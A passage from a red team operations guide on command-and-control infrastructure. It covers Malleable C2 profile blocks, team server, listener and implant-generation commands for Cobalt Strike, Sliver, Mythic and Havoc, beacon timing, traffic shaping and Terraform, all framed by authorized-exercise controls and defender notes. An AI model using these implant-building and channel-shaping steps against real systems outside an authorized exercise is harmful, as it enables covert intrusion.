  anywhere the header can be supplied by the client
  side.
  Behind the redirectors built in earlier deep
  dives, this setting is what makes team-server
  logs show target-side egress addresses instead of
  the redirector's.
- `header` here adds a header to all responses.
- The profile language has no statement that
  removes a response header; a header the claimed
  server identity would not send is kept out by
  not setting it, and a header added by another
  layer is stripped at that layer — at the
  redirector, for example, with the Apache
  `Header unset` directive used in the redirector
  deep dive.

### The https-certificate block

A profile can direct the team server to generate
its listener certificate with chosen subject fields,
or to use a key store holding a real certificate:

```
https-certificate {
    set C "US";
    set CN "channel.example-operation.invalid";
    set L "Springfield";
    set O "Example Operation";
    set OU "Infrastructure";
    set ST "IL";
    set validity "365";
}
```

Or, with an existing key store:

```
https-certificate {
    set keystore "channel.store";
    set password "recorded-in-the-operations-vault";
}
```

The operational guidance from the TLS deep dive
applies with full force: a self-generated
certificate with invented subject fields is a
public statement that the host is not what it
claims, visible to any scanner.
Where the channel's public face needs a real
certificate, the documented route is a real
issuance imported as a key store, and the profile
above is the mechanism — not a substitute for
issuance.

### The dns-beacon block

For DNS listeners, `dns-beacon` tunes the DNS
channel the DNS deep dive analysed:

```
dns-beacon {
    set dns_idle "8.8.8.8";
    set dns_max_txt "252";
    set dns_sleep "0";
    set dns_ttl "1";
    set maxdns "255";
    set dns_stager_prepend ".resources";
    set dns_stager_subhost ".cdn";
    beacon "d";
    get_A "a";
    get_AAAA "aaaa";
    get_TXT "txt";
    put_metadata "meta";
    put_output "out";
}
```

- `dns_idle` is the address returned when there is
  no tasking, letting idle answers look like an
  ordinary resolution result.
- `dns_max_txt` caps the bytes carried per TXT
  answer.
- `dns_sleep` inserts a delay, in milliseconds,
  between DNS requests.
- `dns_ttl` sets the time-to-live on the listener's
  answers — the caching lever the DNS deep dive
  analysed.
- `maxdns` caps how far up the name the encoding
  may reach, bounding query-name length.
- The `beacon`, `get_A`, `get_AAAA`, `get_TXT`,
  `put_metadata`, and `put_output` statements name
  the subdomain markers that distinguish request
  kinds — the channel's internal addressing, and
  therefore part of ground truth: a defender given
  these markers can classify every query in the
  resolver log by function.

### Host headers, user agents, and consistency

Three consistency rules decide whether a profile
survives contact with a reviewer:

- The profile's Host values, the redirector's
  expected Host values, and the certificate's names
  must be one set.
  Any disagreement is a lab-test failure, and in
  the field it is a channel that fails closed in
  ways that look like detection.
- The User-Agent must be plausible for the hosts
  the agent runs on and stable for the exercise.
  A desktop-browser agent string from a server with
  no browser is a process-context contradiction of
  exactly the kind defenders are taught to hunt.
- URIs, headers, and body dressing that imitate a
  specific real service invite the scope question
  the authorization rules already answer: imitation
  that deceives third parties outside the exercise
  is out of bounds.
  Profile dressing should be generic and owned —
  plausible HTTP, not a counterfeit of a named
  service's real API.

### Profiles as ground truth

The finished profile file is filed with the build
record and handed to defenders in the ground-truth
pack, in full.
From it, a detection engineer can derive:

- Every URI, header, and parameter the channel uses.
- The exact transform chains, hence the exact wire
  encoding of metadata and results.
- The sleep and jitter that drive timing analytics.
- The DNS markers and caps that drive resolver
  analytics.

An operator who will not hand over the profile is
asking defenders to detect a channel whose design
is secret from them — which contradicts the
exercise model the authorization established, and
is recorded as a finding about the exercise, not
about the defenders.

## Deep dive: Framework tradecraft — Cobalt Strike

Cobalt Strike is a commercial red team platform
built around three components: the team server,
which hosts listeners and the operation's data; the
operator client, a graphical application that
connects to the team server; and Beacon, the agent.
Its documentation is extensive and its terminology —
listeners, beacons, aggressor — is the vocabulary
much of the field uses.
This chapter covers the platform at the depth its
public documentation supports, with the exercise
controls of this skill applied throughout.

### Team server: placement and hardening

The team server is the operation's crown jewel: it
holds tasking authority over every agent and the
full record of the operation.

Documented operating facts:

- The team server runs on Linux and is started with
  the `teamserver` script, which takes the server's
  external address, a password for operator
  connections, and optionally a Malleable C2 profile
  and a kill date:

```bash
./teamserver 203.0.113.10 RecordedOperatorPassword exercise.profile 2026-12-31
```

- Operators connect with the Cobalt Strike client
  to the team server's management port, 50050 by
  default, authenticating with the team server
  password and their own identity as the deployment
  configures it.
- The server's data — beacons, downloads, logs,
  credentials collected under the rules of
  engagement — lives in its data store on that
  host.
  Whoever owns the host owns the operation's
  evidence.

Hardening standard for an exercise build:

- The management port is reachable only from the
  operator network — firewall rules and, where the
  design uses one, the VPN — never from the
  internet at large and never from the target side.
  A team server whose 50050 answers the world is
  the single most scanned-for Cobalt Strike artefact
  in existence; internet-wide researchers enumerate
  exposed team servers as a matter of routine.
- The host runs nothing else.
  No mail, no file sharing, no second engagement.
- System and application logging ships off the host
  to the log sink; the team server's own logs are
  evidence and are configured, not assumed.
- The profile is loaded from the build record, its
  hash recorded, so the running server can be tied
  to the approved design.
- The kill date argument is set to the end of the
  exercise window.
  It is a documented, built-in stop condition:
  listeners refuse new work after it, which makes
  it the cheapest scope control the platform
  offers and its absence in a build a review
  finding.

### Listeners

A listener is a configured endpoint definition:
a name, a payload type, the address and port it
binds or the redirector address it advertises, and
the profile that shapes it.

Documented listener families:

| Listener family | Transport | Notes |
|---|---|---|
| HTTP and HTTPS Beacon | Web polling through a redirector in exercise designs | Shaped by the Malleable C2 profile |
| DNS Beacon | DNS through the channel domain's delegation | Tuned by the profile's dns-beacon block |
| SMB Beacon | Named-pipe peer-to-peer | Binds a pipe on a parent agent; no direct egress |
| TCP Beacon | Direct TCP, bind or reverse patterns | Used where the design calls for a raw channel |
| Foreign listeners | Hand-off points to another framework's session | Interoperability mechanism; each side remains separately inventoried |

Listener discipline:

- One listener per profile and target group, named
  for the exercise, so logs separate cleanly.
- The advertised address in the listener is the
  redirector's, never the team server's, in any
  design where a redirector exists.
- Listeners are created from the build record and
  deleted at teardown; an undocumented listener
  found in review is treated as an inventory
  breach, because it is one.

### Beacon behaviour configuration

Beyond the profile, Beacon's documented session
behaviour includes:

- Sleep and jitter changes at runtime from the
  operator console, which are scope-visible events:
  the exercise record notes every change, because
  each one rewrites the timing ground truth.
- Working-time restrictions, where Beacon only
  communicates inside defined hours.
- Kill dates at both profile and payload level.
- Exit behaviour: the operator can task Beacon to
  exit, and the teardown phase verifies silence
  per agent rather than assuming it.

### Aggressor Script concepts

Aggressor Script is Cobalt Strike's scripting
language, a dialect of the Sleep scripting
language, used to extend the client: custom menus,
event handlers that react to new beacons or
output, and automation of repetitive operator
actions.

Exercise-relevant properties:

- Scripts run in the operator client and can act
  on events automatically.
  An automation that tasks beacons on an event is
  an operator action taken by software; it is
  reviewed, versioned, and filed like any other
  part of the build, and its actions appear in
  the same logs.
- Community scripts are third-party code with
  operator-level power.
  The build record names every script loaded, its
  source, and its review result; loading an
  unreviewed script into an exercise client is
  the Cobalt Strike form of the unreviewed-tool
  mistake.
- Event handlers that react to out-of-scope
  contact must implement the authorization rule —
  log, do not task, notify — and that behaviour
  is tested with a deliberate out-of-scope lab
  check-in before the window opens.

### Operator workflow in an exercise

A disciplined session, end to end:

1. Connect to the team server over the operator
   network; confirm the profile and listeners
   match the build record.
2. Confirm the inventory of beacons expected in
   the window; investigate any check-in that is
   not on the list before tasking anything.
3. Task only actions the rules of engagement name,
   recording the operational reason in the
   operator log as the task is issued.
4. Watch result sizes against the data limits;
   pause collection that approaches them.
5. At window end, task exits, export the logs to
   the agreed archive, and hand the listener and
   profile inventory to teardown.

### Cobalt Strike: defender notes

The platform's popularity makes it the best
documented detection target in the field:

- Default and common artefacts — default
  certificate characteristics, default 404 and
  page behaviours of listeners, characteristic
  URI patterns from public profiles — are catalogued
  by defenders and researchers and are exactly
  what a customized exercise profile is supposed
  to move away from, with the movement measured,
  not asserted.
- Team-server fingerprinting research, published
  by multiple security firms over several years,
  demonstrates that exposed team servers can be
  enumerated and attributed to campaigns from
  their network artefacts alone.
  The exercise lesson cuts the other way: keep
  the server unexposed and the enumeration has
  nothing to find.
- Beacon's in-memory and staging artefacts are
  the subject of a large endpoint-detection
  literature; the endpoint findings of an exercise
  should be reported against that literature's
  categories so the client can compare its
  results with the field's.

## Deep dive: Framework tradecraft — Sliver

Sliver is an open-source, cross-platform C2
framework written in Go, developed by Bishop Fox
and documented in its public wiki and command
reference.
Its agent is called an implant; its server supports
multiple simultaneous operators; its transports
include mutual TLS, HTTP and HTTPS, DNS, and
WireGuard.
This chapter follows Sliver's documented command
surface.

### Server, operators, and multiplayer

Sliver's server runs as a daemon; operators connect
with the Sliver client using per-operator
configuration files that carry the operator's
identity and the keys the mutual authentication
requires.

Documented commands for standing up multiplayer
operation include:

```text
sliver-server
```

Starting the server binary in daemon mode, and,
from the server console:

```text
multiplayer
new-operator --name operator-one --lhost 203.0.113.10
```

which generates a client configuration file for
that operator, and:

```text
operators
```

which lists the operators known to the server.

Exercise application:

- One named operator configuration per human,
  exactly as the authorization rules require of
  any framework; shared configurations are shared
  accounts and are forbidden for the same reason.
- Operator configurations are credentials.
  They are issued, inventoried, and revoked by
  name, and a lost configuration is a credential
  incident inside the exercise, handled by
  regeneration and server-side revocation, not by
  copying another operator's file.
- Multiplayer mode's value to an exercise is the
  audit trail: actions are attributable per
  operator in the server's records, which the
  report relies on.

The client is started and connects with its
configuration:

```bash
sliver-client import operator-one.cfg
sliver-client
```

### Listeners in Sliver

Sliver starts listeners from the operator console.
The documented listener commands include:

```text
mtls
https
http
dns
wg
```

Each starts the corresponding listener type, with
flags for bind address, port, and related options
shown by the command's own help:

```text
https --help
jobs
```

`jobs` lists running listeners and background jobs,
and a job is stopped by its identifier:

```text
jobs
kill <job-id>
```

Listener discipline mirrors the Cobalt Strike
chapter: one listener per profile and target group,
advertised through the redirector where the design
has one, and every listener present in the
inventory before the window opens.

### Generating implants

Implants are generated from the console with the
`generate` command, whose documented flags select
the transport and target:

```text
generate --mtls 203.0.113.10:8888 --os windows --arch amd64 --format exe
generate --http https://channel.example-operation.invalid --os linux --arch amd64 --format exe
generate --dns channel.example-operation.invalid --os windows --arch amd64
```

Documented flag families include:

| Flag family | Purpose |
|---|---|
| Transport flags such as `--mtls`, `--wg`, `--http`, `--https`, `--dns` | Select the C2 transport and its endpoint |
| `--os` and `--arch` | Select the target platform and architecture |
| `--format` | Select the output form, such as executable or shared library, among those the platform supports |
| `--name` | Name the implant so sessions and inventory can refer to it |
| `--save` | Write the generated implant to a chosen directory |
| `--reconnect-interval` and related timing flags | Set the implant's retry behaviour where the transport supports it |
| `--debug` and symbol-related options | Control build artefacts relevant to lab analysis |

Generation is a build event: the implant name, its
transport, its endpoint, its timing flags, and the
hash of the produced file all enter the inventory
at generation time, not at deployment time.
An implant generated and never deployed is still an
artefact the teardown must account for.

### Sessions, implants, and tasking

The console separates generated implants from live
sessions:

```text
implants
sessions
use <session-id>
info
```

- `implants` lists what has been generated.
- `sessions` lists live, interactive sessions.
- `use` selects the session subsequent commands
  task.
- Inside a session, documented commands include
  the ordinary operator set for the platform —
  shell access, file operations, process listing,
  and information gathering — each used only as
  the rules of engagement allow.

Sliver also documents background or beacon-style
operation for implants whose transports check in
periodically rather than holding a session; the
console distinguishes the two states, and the
operator log records which mode each in-scope
target ran in, because their timing ground truth
differs.

### Sliver transports, honestly assessed

- Mutual TLS is Sliver's flagship transport:
  fast, fully interactive, and authenticated in
  both directions by the framework's own
  certificates.
  Its network shape is a direct TLS connection
  to the listener — which is why exercise designs
  place it behind the same redirector and egress
  discipline as any direct channel.
- WireGuard transport gives the implant a tunnel
  into a small virtual network the server hosts;
  containment review must treat that network as
  part of the infrastructure, with its own
  addressing and teardown.
- HTTP and HTTPS transports fit the polling model
  and the redirector pattern directly.
- DNS transport inherits every property of the
  DNS deep dive, including the throughput
  arithmetic; Sliver's implementation does not
  repeal the substrate's limits.

### Sliver: defender notes

- Sliver's implants are Go binaries with the
  platform's characteristic build artefacts;
  endpoint detection research covers them, and
  exercise findings should be mapped to process
  and network behaviour rather than to any single
  artefact.
- The framework's certificates and listener
  behaviours are documented and fingerprintable
  when left at defaults; the TLS deep dive's
  measurement discipline applies unchanged.
- Multiplayer audit records make Sliver exercises
  straightforward to reconstruct — when the
  operators actually use their own configurations.

## Deep dive: Framework tradecraft — Mythic

Mythic is an open-source, cross-platform C2
framework whose defining architectural choice is
containerization: the core services and every
agent and profile run as separate containers,
orchestrated through a documented command-line
management tool.
Its public documentation describes the architecture
openly, and this chapter follows it.

### Architecture

A Mythic deployment consists of:

- The Mythic core: a web-based operator interface,
  an API layer, a database, and supporting
  services for file storage and event streaming.
- Agent containers: each supported agent — the
  documented catalogue includes agents for Windows,
  Linux, and macOS written in several languages —
  runs in its own container and translates between
  Mythic's tasking format and the agent's own
  protocol.
- C2 profile containers: each transport profile —
  HTTP-family profiles and others from the
  catalogue — runs in its own container, receives
  agent traffic, and passes messages to the core.

The operator works in the web interface; tasks are
issued to an agent's callbacks — Mythic's term for
an agent instance's check-in identity — and results
return through the same container path.

Why the architecture matters to an exercise:

- Component boundaries are inventory boundaries.
  Each installed agent and profile is a named
  container with a version, which makes the build
  record unusually concrete.
- Adding a capability means installing a container,
  which is a reviewable event with a source — a
  repository — attached.
- The web interface's event and tasking logs are
  the operation's central record, and their export
  is part of the ground-truth pack.

### Management with mythic-cli

Installation and lifecycle are managed on the
Mythic host with the documented `mythic-cli`
tool.
Representative documented commands:

```bash
sudo ./mythic-cli status
sudo ./mythic-cli start
sudo ./mythic-cli stop
sudo ./mythic-cli logs
```

Installing an agent or profile from its public
repository:

```bash
sudo ./mythic-cli install github https://github.com/MythicAgents/Apollo
sudo ./mythic-cli install github https://github.com/MythicC2Profiles/http
```

Installing from a local folder, for reviewed or
modified components:

```bash
sudo ./mythic-cli install folder ./mythic-agents/apollo
```

And starting or stopping an installed service:

```bash
sudo ./mythic-cli start apollo
sudo ./mythic-cli status
```

Build discipline that follows from the tooling:

- Every `install` line is a supply-chain decision.
  The build record names the repository, the
  version or commit the install resolved to, and
  the reviewer.
  Installing straight from a moving branch during
  an exercise window makes the build
  unreproducible; pin and record.
- The Mythic host is a Docker host, and its
  hardening is Docker hardening: the daemon's
  socket is root-equivalent, image provenance
  matters, and the management interface is bound
  to the operator network like any team server's.
- Resource accounting is real: each container is
  small, but a full catalogue is not.
  The inventory lists installed components, and
  teardown removes the ones the exercise added.

### Agents and profiles in the catalogue

The documented catalogue's shape, without
pretending completeness:

- Agents differ by platform and language: a
  .NET agent for Windows, a Python agent that
  suits Linux and macOS targets, native agents
  for specific platforms, and community additions.
  Selection follows the target environment and
  the team's ability to explain the agent's
  behaviour to defenders.
- Profiles differ by transport: the HTTP profile
  is the general-purpose default, and additional
  profiles implement other transports from the
  taxonomy in this skill.
  A profile container's configuration — its
  listening ports, its message formats, its
  encryption settings as the profile defines
  them — is part of the build record exactly as
  a Malleable C2 profile is for Cobalt Strike.

Payloads are generated through the web interface's
build flow: choose the agent, choose the profile
and its parameters, choose the output format, and
record the resulting build's parameters and hash.
The generation parameters are the ground truth for
that payload's channel behaviour, and they are
filed per payload, not summarized.

### Operator workflow and tasking

In the interface, the operator works with
callbacks:

- A new callback appears when an agent first
  checks in, carrying its host, user, process,
  and integrity context as the agent reports
  them.
- Tasks are issued per callback from the agent's
  command set — the documented commands each
  agent implements, such as shell execution, file
  listing and transfer, and process listing —
  and every task and its output are retained in
  the operation's history.
- Operators can annotate, tag, and search the
  history, which the exercise uses for its daily
  reconciliation: the interface's record and the
  operators' log must agree, and disagreements
  are investigated the same day.

Multi-operator work is native: accounts are
individual, operations can be separated within
one deployment, and the authorization rule —
named operators only, on the named operation —
maps directly onto Mythic's account and operation
structure.

### Mythic: defender notes

- The container architecture cuts both ways: the
  operator's infrastructure is well separated,
  and the agent on the endpoint is still one
  process with one channel, detectable by the
  same endpoint and network layers as any other
  framework's.
- Profile containers terminate the channel on the
  Mythic host or its redirector; the redirector
  discipline of this skill applies in front of
  them unchanged.
- Mythic's strength for defenders is its record:
  an exercise run on Mythic can produce a
  complete, timestamped tasking history from the
  interface's own logs, and reviewers should ask
  for that export by name.

## Deep dive: Framework tradecraft — Havoc

Havoc is an open-source C2 framework, publicly
documented in its project documentation and
wiki, built around a team server, a graphical
operator client, and an agent called Demon.

At the depth public documentation supports:

- The team server is configured by a profile
  file in Havoc's own profile syntax, which
  names the team server block, the operators,
  and the listeners.
  The documented structure has this shape, with
  the operation's own recorded values in a real
  build:

```text
Teamserver {
    Host = "203.0.113.10"
    Port = 40056
    Build {
        Compiler64 = "/usr/bin/x86_64-w64-mingw32-gcc"
        Compiler32 = "/usr/bin/i686-w64-mingw32-gcc"
        Nasm = "/usr/bin/nasm"
    }
}

Operators {
    user "operator-one" {
        Password = "value-held-in-the-operations-vault"
    }
}

Listeners {
    Http {
        Name = "Exercise HTTP"
        Hosts = [
            "203.0.113.10"
        ]
        HostBind = "0.0.0.0"
        PortBind = 8443
        PortConn = 8443
        Secure = true
    }
}
```

- Demon is generated for the target platform
  from the client, against a configured listener,
  with HTTP-family transports among the
  documented options.
- The client presents sessions, a console per
  session, and the agent's command set in the
  style operators of other frameworks recognize.

Exercise treatment:

- Havoc's public documentation is thinner than
  Cobalt Strike's, Sliver's, or Mythic's.
  A team choosing it must be able to explain its
  logging completeness from its own lab testing,
  because the framework-selection criteria in
  this skill — audit logging, access control,
  stop capability — are verified empirically, not
  read off a manual.
- The team server profile file contains operator
  credentials in the documented form above; it
  is handled as a credential file, permissioned
  accordingly, and its values live in the
  operation's vault, not in chat or tickets.
- Where documentation runs out, this skill's
  rule applies: the lab proves behaviour, the
  record states what was proven, and no claim
  is made beyond it.

## Deep dive: Framework tradecraft — Brute Ratel C4

Brute Ratel C4 is a commercial red team platform
built around an agent called the Badger and an
operator interface called the Commander.
Its vendor documentation is provided to licensed
customers; public material describes the
architecture and feature families at a higher
level than the open frameworks' manuals.

What can be stated from public material:

- The Badger is generated against listeners in
  the manner of other modern frameworks, with
  documented transport families that include
  HTTPS and DNS among others.
- The platform emphasizes endpoint-detection
  evasion testing as its design centre, which
  makes its exercises primarily endpoint
  exercises; network ground truth still follows
  this skill's channel discipline.
- Operator authentication, logging, and teardown
  are evaluated by the licensed team's own
  testing against the framework-selection
  criteria, because the public record does not
  support deeper claims here.

The honest limit is the point of this short
chapter: a skill that invented command syntax
for a closed platform would be fabricating.
Teams that run Brute Ratel under license work
from the vendor's documentation, and this
skill's contribution is the surrounding
discipline — scope, redirectors, logging,
ground truth, teardown — which is identical
whatever badge the agent carries.

## Deep dive: Framework tradecraft — PoshC2 and Empire

Two open frameworks with long public histories
complete the survey.
Both are documented well enough to summarize
their operating models; both also carry an
honest maintenance caveat that design reviews
must weigh.

### PoshC2

PoshC2 is an open-source proxy-aware C2
framework, developed and documented publicly,
with a server traditionally run on Linux and
agents — it calls them implants — for Windows
in PowerShell and .NET forms, among others.

Documented operating shape:

- The server is installed from the project's
  packages and managed with its documented
  tooling; a new project holds the operation's
  configuration, database, and logs.
- Implants are generated from the server
  console against the project's configured
  URLs, and check in over HTTPS-family
  transports shaped by the project's
  configuration — including its documented
  approach of serving implants and tasking
  through ordinary-looking web paths.
- The console provides the operator workflow:
  list implants, select one, issue commands
  from its module set, review output.
  Representative console vocabulary from the
  project's documentation includes listing
  implants, interacting with a chosen implant,
  and loading modules for the tasks the rules
  of engagement allow.

PoshC2's design centre — a proxy-aware implant
that fits environments where egress is only
through an authenticated web proxy — makes it
a historically important teaching example for
the egress question in the workflow: the
channel must fit the target's real egress, and
PoshC2 was built for environments where that
egress is narrow and inspected.

### Empire

Empire is an open-source post-exploitation
framework with a long lineage: originally a
PowerShell and Python framework, later
rewritten with a server, a documented REST API,
and the Starkiller graphical interface.

Documented operating shape:

- The server maintains listeners, generates
  stagers — its term for the small initial
  payloads that establish an agent — and holds
  agents and their tasking history.
- The operator workflow, through the API or
  Starkiller, follows the pattern the field
  knows: create a listener, generate a stager
  for it, manage agents, run modules from the
  framework's library against an agent, review
  results.
- Its module library is extensive and
  community-grown, which imports the
  unreviewed-code rule at scale: every module
  used in an exercise is named and reviewed in
  the build record.

Maintenance caveat, stated for both frameworks:
open C2 projects change maintainers, pause, and
revive.
The framework-selection criteria require a
maintained, documented, understood tool.
A design review that proposes either framework
must evidence its current maintenance state and
the team's own lab verification, rather than
relying on reputation from its most active
years.
That caveat is not a dismissal — both frameworks
remain effective teaching and testing tools
where the evidence supports them — it is the
same standard applied to every framework in
this survey.

### Framework comparison for design reviews

| Framework | Licence model | Server shape | Signature strength for exercises |
|---|---|---|---|
| Cobalt Strike | Commercial | Single team server, GUI client | Profile language and documentation depth |
| Sliver | Open source | Daemon server, console clients, multiplayer | Cross-platform implants, transport breadth |
| Mythic | Open source | Containerized services, web interface | Component accounting, tasking history |
| Havoc | Open source | Team server, GUI client | Modern agent design; thinner public docs |
| Brute Ratel C4 | Commercial | Vendor-documented server and client | Endpoint-focused testing; closed docs |
| PoshC2 | Open source | Project-based server and console | Proxy-aware implant design |
| Empire | Open source | Server plus API and Starkiller UI | Module library breadth |

No row of this table is a recommendation.
The recommendation is produced per exercise by
the selection criteria: audit logging, access
control, stop capability, transport fit,
maintenance, and teardown — scored from the
team's own lab evidence.

## Deep dive: Beacon behaviour — sleep, jitter, and tasking models

A beacon is an agent that initiates contact on a
schedule.
Its behaviour is defined by a handful of parameters,
and those parameters are simultaneously its
operational character and its detection surface.
This deep dive treats them quantitatively, because
both the operator's promises and the defender's
analytics are arithmetic before they are anything
else.

### Sleep and jitter: the core mathematics

Definitions, as frameworks document them:

- Sleep, or sleeptime: the base interval between
  check-ins, in seconds or milliseconds depending
  on the framework.
- Jitter: a percentage by which each realized
  interval is randomly varied around the base.

The common documented jitter model is uniform:
each interval is drawn from the range

```text
sleep x (1 - jitter)  to  sleep x (1 + jitter)
```

with jitter expressed as a fraction.
Some implementations vary only downward or use a
different distribution; the framework's
documentation for the version in use is the
authority, and the ground-truth pack records the
model, not just the two numbers.

Worked example.
Sleep 60 seconds, jitter 25 percent, uniform and
symmetric:

- Realized intervals fall between 45 and 75
  seconds.
- The mean interval remains 60 seconds.
- The standard deviation of a uniform distribution
  over a range of width 30 seconds is 30 divided
  by the square root of 12 — about 8.7 seconds.
- Expected check-ins per hour remain 60; jitter
  redistributes them in time without changing
  their rate.

What jitter does to naive detection:

- An exact-interval detector — alert on precisely
  60.0-second spacing — fails immediately.
- A histogram of intervals still shows a hard
  bounded range with sharp edges at 45 and 75,
  which natural traffic rarely produces.
- The sequence of intervals carries the
  distribution's shape even when individual
  intervals look unremarkable; long-window
  statistics recover the parameters, as the
  detection deep dive shows.

What jitter does not do:

- It does not change the mean rate, the total
  request count, or the bytes moved.
  Volume analytics are untouched by it.
- It does not decorrelate activity-driven
  patterns: an agent that returns results right
  after tasking still betrays the tasking rhythm
  through its uploads.
- It does not survive aggregation: ten agents
  with the same parameters produce a combined
  process whose regularity is easier, not
  harder, to measure.

### Sleep as an operational cost

Every second of sleep is a second of tasking
latency and a second of kill latency:

- Worst-case time for an operator's task to
  reach the agent is one full realized interval
  plus transfer time.
- Worst-case time for a stop instruction is the
  same.
  An exercise whose stop conditions require
  halting within a stated number of minutes has
  thereby set a ceiling on sleep, and the design
  record should show that derivation.
- Long sleeps conserve nothing on the endpoint
  that matters to safety; they trade defender
  visibility for operator blindness in equal
  measure, and the trade must be argued in the
  design review, not assumed.

### Working hours and kill dates

Two documented behaviour families bound when a
beacon is alive at all:

Working time.
The agent communicates only inside a defined
window — typically the target's business hours —
and is silent outside it.
Operationally this matches tasking to the hours
when operators and owners are present, which an
exercise usually wants anyway.
For detection, a channel that exists only from
09:00 to 17:00 in the target's time zone has a
daily rhythm that is itself a feature; defenders
model it rather than averaging it away.

Kill date.
The agent, the payload, or the listener refuses
to operate after a stated date.
In exercise design the kill date is set to the
window's end as a backstop to the stop
instruction: even if every operator action fails,
the channel has a built-in end.
The design record states the kill date, where it
is enforced — agent, profile, listener, or
several — and what the agent does when it passes:
exit, delete, or merely sleep.
Those are different teardown claims and the
report must not blur them.

### Tasking models

| Model | How tasks flow | Latency | Traffic shape |
|---|---|---|---|
| Pure polling | Tasks wait for the next check-in | Up to one interval | Uniform; uploads follow tasking |
| Poll with priority wake | A lightweight signal shortens the current sleep | Reduced, design-dependent | A second, sparser signal to detect |
| Interactive session | A task promotes the agent to a persistent connection | Near-immediate while open | A visible mode change: long connection, higher volume |
| Store-and-forward via rendezvous | Tasks and results exchange through a service | Service poll interval | Service audit rhythm; no direct session |

Mode changes are detection events.
An agent that polls quietly for days and then
holds a two-hour interactive session has drawn
its own timeline on the network record, and the
ground-truth pack must include session start and
end times so defenders can be scored fairly on
seeing them.

Sliver's session-versus-beacon distinction and
Cobalt Strike's interactive Beacon commands both
implement the promotion pattern; the exercise
record names which agents were ever promoted,
when, and by whom.

### Randomization beyond jitter

Frameworks and profiles add further variation,
each with a measurable residue:

- URI and header rotation across a set spreads
  requests over several constant strings; the
  set itself becomes the signature, and its size
  bounds the spreading.
- Response-size padding varies byte counts within
  a range; totals over a window still track real
  data volume.
- Randomized retry counts and backoff vary failure
  behaviour; the failure distribution remains
  estimable from enough samples.

The general law, which the detection deep dive
formalizes: randomization moves signal between
features; it does not delete signal.
A design review that hears "randomized, therefore
undetectable" asks which feature received the
signal and how the ground truth will show it.

### Beacon behaviour: build checklist

- [ ] Sleep, jitter value, jitter model, and
      distribution recorded from the framework's
      documentation for the version in use.
- [ ] Mean rate and aggregate rate across agents
      computed and checked against exercise
      limits.
- [ ] Stop-latency ceiling derived from the stop
      conditions and shown to bound the sleep
      choice.
- [ ] Working hours and kill date set, recorded,
      and their post-expiry agent behaviour
      named.
- [ ] Tasking model per agent recorded, with
      every interactive promotion logged as an
      event.
- [ ] Rotation sets — URIs, headers, padding
      ranges — listed in the ground-truth pack.

## Deep dive: Traffic shaping and blending

Traffic shaping is the set of choices that make a
channel's observable pattern resemble the pattern
of some legitimate traffic class.
Blending is the claim that the resemblance holds.
This deep dive keeps the two separate, because
exercises fail when a shaping choice is mistaken
for a blending proof.

### The features a shaper can actually touch

- Timing: intervals, bursts, daily rhythm —
  governed by the beacon parameters of the
  previous deep dive.
- Sizes: request and response size distributions,
  shaped by padding, chunking, and the exchange
  shape chosen for the channel.
- Content shape: URIs, headers, content types,
  and body structure, shaped by the profile.
- Destination shape: the domain's age, category,
  and certificate posture, shaped by domain and
  TLS operations.
- Protocol shape: the TLS fingerprint and HTTP
  behaviours, shaped by the client stack the
  framework uses.

Each feature is shaped against a named baseline
or it is not shaped at all — it is merely
decorated.
The baseline is measured from the target
environment: what its real applications send, to
where, in what sizes, at what times.
A profile shaped against the operator's idea of
the web, rather than the client's measured
baseline, blends with the idea and stands out
from the environment.

### Where shaping succeeds and where it cannot

Shaping succeeds at the level of the individual
request: a single check-in can be made genuinely
indistinguishable from a single legitimate
request of the imitated class.
That is a real and limited achievement.

It strains at the level of the process over time:

- Legitimate applications have work rhythms —
  user activity, business cycles, update
  schedules — that produce their timing.
  A beacon's rhythm is a timer, and over long
  windows the timer shows through any jitter, as
  the timing analytics formalize.
- Legitimate destinations have populations: many
  hosts talk to them, with varied clients.
  A channel domain talked to by three hosts, all
  with the same fingerprint, in the same rhythm,
  is a population of three, and no per-request
  shaping changes that.
- Legitimate services behave like services under
  probing: they have content, history, and
  errors with depth.
  The redirector's decoy is a facade of finite
  depth, and the design record should state the
  depth honestly — what a curious visitor, a
  scanner, and a categorization crawler each
  actually receive.

### The imitation boundary

The authorization rules draw the line this deep
dive enforces technically:

- Shaping toward a class — "ordinary JSON API
  traffic", "ordinary software-update checks" —
  is profile design.
- Shaping into a specific real service —
  copying its URIs, its headers, its response
  bodies so that observers believe the traffic
  is that service — is impersonation of a third
  party.
  It deceives people outside the exercise, it
  abuses the imitated service's reputation, and
  it is out of scope unless that service's owner
  and the engagement owner have both agreed in
  writing, which in practice means it does not
  happen.
- The decoy site must be the operation's own
  content: lawful, owned, and consistent with
  the category the domain claims.

### Measuring blending honestly

A blending claim in a report is a measurement
claim and is written like one:

- Name the sensor or analyst process that
  evaluated the traffic.
- Name the baseline it compared against.
- State what was indistinguishable and at what
  aggregation: per request, per hour, per day.
- State what was not: the features that still
  separated the channel, whether or not the
  exercise's defenders exploited them.

The strongest honest outcome an exercise can
report is usually of this form: individual
requests matched the baseline class; the channel
was nevertheless identifiable at the day scale
by destination rarity and timing — which tells
the client exactly where its detection
investment pays, and is worth more than a
blanket claim of stealth in either direction.

## Deep dive: Infrastructure as code for red teams

Disposable infrastructure that is built by hand is
disposed of by memory.
Infrastructure as code exists in this discipline for
the same reason the inventory does: so that what was
built can be reviewed before it exists, rebuilt
identically when it must be, and destroyed completely
when the exercise ends.
This deep dive uses Terraform, the most widely
documented provisioning tool in red team practice,
with real HashiCorp Configuration Language throughout.
The examples provision a redirector and its DNS on
two providers; the patterns transfer.

### What code buys an exercise

- Review before build: the plan output is a diff of
  what will exist, readable by the engagement owner
  before any asset is created.
- Identity between builds: the lab redirector and
  the exercise redirector come from the same code,
  so lab results transfer.
- Teardown by construction: `terraform destroy`
  removes what the configuration created — and the
  limits of that sentence are examined below, because
  teardown claims must be exact.
- The code is part of the build record: filed, it
  lets a reviewer rebuild the design on paper and
  check the inventory against it line by line.

### Terraform workflow, as documented

```bash
terraform init
terraform fmt -check
terraform validate
terraform plan -out=exercise.tfplan
terraform apply exercise.tfplan
terraform output
terraform destroy
```

- `init` downloads the providers the configuration
  names and prepares the working directory.
- `fmt` and `validate` check formatting and
  configuration validity without touching any
  provider.
- `plan` computes the changes and, with `-out`,
  saves them as the exact artefact a reviewer
  approves.
- `apply` executes a saved plan without re-deciding
  it.
- `destroy` plans and executes removal of the
  managed resources.

State is the discipline's centre of gravity:
Terraform records what it manages in a state file.
For an exercise, the state file is both evidence and
a credential-bearing artefact — it can contain
addresses, identifiers, and generated secrets — so
it is stored in the operation's controlled storage,
access-logged, and destroyed or archived with the
rest of the record at teardown, never left in a
personal cloud drive or a chat attachment.

